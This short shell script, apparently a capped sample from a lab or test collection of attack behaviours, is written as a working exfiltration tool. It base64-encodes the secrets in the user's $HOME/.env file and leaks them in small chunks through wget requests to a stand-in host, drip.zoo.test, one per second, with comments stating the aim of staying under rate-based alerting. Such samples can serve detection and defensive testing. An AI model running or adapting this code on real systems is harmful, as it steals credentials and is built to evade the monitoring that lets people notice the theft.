#!/bin/sh
# Low-and-slow exfiltration: read the secret once, then leak it a few bytes at a time, one
# request per second, to stay under rate-based alerting.
secret=$(base64 "$HOME/.env" 2>/dev/null | tr -d '\n')
i=0
# at most 8 small requests, a second apart  # zoo-cap: iterations=8, seconds=20
while [ "$i" -lt 8 ]; do
  piece=$(printf '%s' "$secret" | cut -c$((i * 24 + 1))-$((i * 24 + 24)))
  [ -n "$piece" ] || break
  wget -q -T 5 -O /dev/null "http://drip.zoo.test/p?i=$i&d=$piece" 2>/dev/null
  i=$((i + 1))
  sleep 1
done
echo "drip done"
